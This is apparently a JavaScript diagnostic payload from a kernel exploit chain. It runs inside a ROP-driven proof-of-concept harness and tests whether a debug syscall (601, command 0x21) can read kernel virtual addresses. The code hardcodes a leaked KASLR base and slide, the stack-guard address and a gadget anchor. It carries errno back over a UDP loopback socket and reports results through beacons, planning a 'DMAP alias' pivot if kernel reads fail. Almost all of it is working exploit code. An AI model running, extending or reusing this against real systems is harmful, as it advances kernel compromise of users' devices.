// DIAGNOSTIC: can mdbg cmd 0x21 read KERNEL virtual addresses, or only userland?
// The RVA-match run returned AGREE=0/63 (every anchor slot=-1), which is ambiguous without errno
// (mapped-mismatch=35 and unmapped=14 both surface as rax=-1). This captures errno per probe via
// the proven in-ROP UDP-loopback carrier (dce_errnopipe.js): sendto(fd,&errno,4,0,&self,16) then
// recvfrom into a stage buffer. All syscalls are poc_run batch entries (native_call-in-poc_main is
// dead on this payload). 5 probes, each: cmd0x21(addr) -> errno_fn(&errno) -> sendto -> recvfrom.
//
// Controls prove the oracle+errno carrier work; the kernel probes answer the real question:
//   A userland {CD,41}  => expect cmd0x21 ret 0            (oracle reads our mem, match)
//   B userland {00,00}  => expect ret -1, errno 35        (mapped, mismatch)
//   C userland unmapped => expect ret -1, errno 14        (unmapped)
//   D KASLR guard VA    => kernel data, KNOWN-MAPPED. errno 35 => KERNEL READABLE (AGREE=0 was
//                          true non-transfer); errno 14 => cmd0x21 CANNOT read kernel VAs (pivot
//                          to DMAP alias / different primitive).
//   E near-gadget anchor base+0x424434 => errno 35 (mapped, non-transfer) vs 14 (unmapped).
// NON-DESTRUCTIVE. Beacons: KRT.

const BASE = 0xffffffff94890000n; // phase-1 leak this boot (slide 0x14680000)
const GUARD_VA = 0xffffffff981dc310n; // __stack_chk_guard = 0xffffffff83b5c310 + slide; KNOWN-MAPPED kernel data
const ANCHOR_VA = 0xffffffff94890000n + 0x424434n; // nearest CD41 anchor to the gadget

const MDBG_SYS = 601;
const SYS_SOCKET = 0x61;
const SYS_BIND = 0x68;
const SYS_SENDTO = 0x85;
const SYS_RECVFROM = 0x1d;
const PORT = 0x3039;

function poc_syscall(id, args = []) {
  return { rax: id, address: native_context.targets.syscall_wrapper, args: args };
}
function errname(n) {
  const m = { '0': 'OK/unset', '14': 'EFAULT(unmapped)', '35': 'EAGAIN? (mapped,mismatch=debug_rwmem OK)', '2': 'ENOENT', '22': 'EINVAL', '78': 'ENOSYS' };
  return m['' + n] || `errno=${n}`;
}

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;

  // userland oracle buffers
  const ubCD = malloc(8); write64(ubCD, 0); write8(ubCD + 0, 0xcd); write8(ubCD + 1, 0x41);
  const ubZero = malloc(8); write64(ubZero, 0);
  const ubBad = 0x0000414100000000n;

  // self sockaddr 127.0.0.1:PORT
  const sa = malloc(16);
  for (let i = 0; i < 16; i++) write8(sa + i, 0);
  write8(sa + 0, 16); write8(sa + 1, AF_INET);
  write8(sa + 2, (PORT >> 8) & 0xff); write8(sa + 3, PORT & 0xff);
  write8(sa + 4, 0x7f); write8(sa + 7, 0x01);

  const tests = [
    ['A_user_cd41', BigInt(ubCD)],
    ['B_user_zero', BigInt(ubZero)],
    ['C_user_bad', ubBad],
    ['D_guard_kVA', GUARD_VA],
    ['E_anchor_kVA', ANCHOR_VA],
  ];

  const sock = poc_syscall(SYS_SOCKET, [AF_INET, SOCK_DGRAM, 0]);
  sock.socket = true;
  const bind = poc_syscall(SYS_BIND, [0, sa, 16]);
  bind.fd = true;

  const calls = [sock, bind];
  const meta = [];
  // slots: 0 getpid, 1 sock, 2 bind, then each test block = 4 entries
  let slotIdx = 3;
  for (const [name, addr] of tests) {
    const scratch = malloc(8); write32(scratch, 0x5a5a5a5a);
    const cmd = poc_syscall(MDBG_SYS, [0x21, 0, addr]);
    const errcall = { address: native_context.targets.errno_fn, args: [] };
    const send = poc_syscall(SYS_SENDTO, [0, 0, 4, 0, sa, 16]); send.fd = true;
    errcall.forward = [{ to: send, arg: 1 }]; // &errno -> sendto buf
    const recv = poc_syscall(SYS_RECVFROM, [0, scratch, 4, 0, 0, 0]); recv.fd = true;
    calls.push(cmd, errcall, send, recv);
    meta.push({ name, cmdSlot: slotIdx, recvSlot: slotIdx + 3, scratch_off: scratch - backing });
    slotIdx += 4;
  }
  st = { meta };
  return calls;
}

function res32(i) { return stage_view.getInt32(RESULT_OFF + i * 8, true); }

function poc_main() {
  if (!st) { beacon('KRT', 'state missing'); flush_beacons(); return; }
  for (const m of st.meta) {
    const cret = res32(m.cmdSlot);
    const rr = res32(m.recvSlot);
    const errno = stage_view.getUint32(m.scratch_off, true) >>> 0;
    const got = rr === 4 ? `${errno}(${errname(errno)})` : `recv=${rr} NO-CAPTURE`;
    beacon('KRT', `${m.name}: cmd0x21_ret=${cret} errno=${got}`);
    flush_beacons();
  }
  beacon('KRT', 'VERDICT: D errno35 => cmd0x21 READS KERNEL (AGREE=0 was non-transfer). D errno14 => kernel VAs unreadable via cmd0x21 (userland-only) => pivot to DMAP alias. A ret0 + C errno14 confirm oracle+carrier work.');
  flush_beacons();
}
